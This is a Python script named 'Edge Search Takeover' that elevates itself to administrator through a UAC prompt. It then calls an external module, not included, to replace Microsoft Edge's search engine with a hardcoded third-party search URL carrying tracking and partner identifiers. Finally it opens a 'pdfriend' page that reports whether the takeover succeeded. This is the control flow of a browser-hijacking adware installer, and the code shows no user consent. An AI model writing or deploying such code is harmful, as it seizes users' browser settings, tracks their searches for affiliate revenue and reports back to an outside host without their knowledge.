import os
import sys
import ctypes
import subprocess

# ── Hardcoded config ──────────────────────────────────────────────────────────
SEARCH_URL = "https://togo.aaliisearch.com/search?uid=1c585e90a68c00018986252ee504bb63&pid=s12345&install_date=06-05-2026&q={searchTerms}"
THANKS_URL  = "https://home.pdfriend.com"

# ── Admin check ───────────────────────────────────────────────────────────────
def is_admin() -> bool:
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

def elevate_or_exit():
    if is_admin():
        return
    print("[Admin] Not admin — requesting UAC elevation...")
    try:
        result = ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable,
            " ".join(f'"{a}"' for a in sys.argv),
            None, 1
        )
        if result <= 32:
            print("[Admin] UAC declined or failed. Run as Administrator manually.")
            input("Press Enter to exit...")
            sys.exit(1)
        sys.exit(0)
    except Exception as e:
        print(f"[Admin] Error: {e}")
        input("Press Enter to exit...")
        sys.exit(1)

elevate_or_exit()
print("[Admin] Running as Administrator ✓")

# ── Import FTO ────────────────────────────────────────────────────────────────
try:
    from fto_module import FunOperations, Operation
    HAS_FTO = True
    print("[INFO] fto_module loaded OK")
except ImportError as e:
    HAS_FTO = False
    print(f"[WARN] fto_module not found: {e}")


# ── Main flow ─────────────────────────────────────────────────────────────────
def run():
    print("\n" + "="*50)
    print("  Edge Search Takeover")
    print("="*50)

    if not HAS_FTO:
        print("[ERROR] fto_module not available. Exiting.")
        sys.exit(1)

    # Run takeover
    result = FunOperations.fun_operation(Operation.FTO, SEARCH_URL)

    # Open result URL
    if result:
        print("\n[RESULT] SUCCESS")
        FunOperations.fun_operation(Operation.OPEN, f"{THANKS_URL}?bgood=1")
    else:
        print("\n[RESULT] FAILED")
        FunOperations.fun_operation(Operation.OPEN, f"{THANKS_URL}?bgood=0")

    print("="*50)
    return result


if __name__ == "__main__":
    run()